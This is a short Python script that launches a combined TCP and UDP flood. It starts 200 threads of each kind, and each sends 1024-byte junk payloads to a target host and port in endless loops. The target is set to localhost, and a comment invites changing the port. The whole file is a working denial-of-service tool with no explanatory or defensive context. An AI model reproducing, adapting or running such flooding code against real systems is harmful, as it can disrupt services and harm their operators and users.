import socket
import threading

TARGET = "127.0.0.1"
PORT = 80   # change to any open port
THREADS = 200

def tcp_flood():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((TARGET, PORT))
            s.send(b"A" * 1024)
            s.close()
        except:
            pass

def udp_flood():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    while True:
        try:
            s.sendto(b"B" * 1024, (TARGET, PORT))
        except:
            pass

print("[*] Starting TCP + UDP Flood on 127.0.0.1")

for i in range(THREADS):
    threading.Thread(target=tcp_flood).start()
    threading.Thread(target=udp_flood).start()
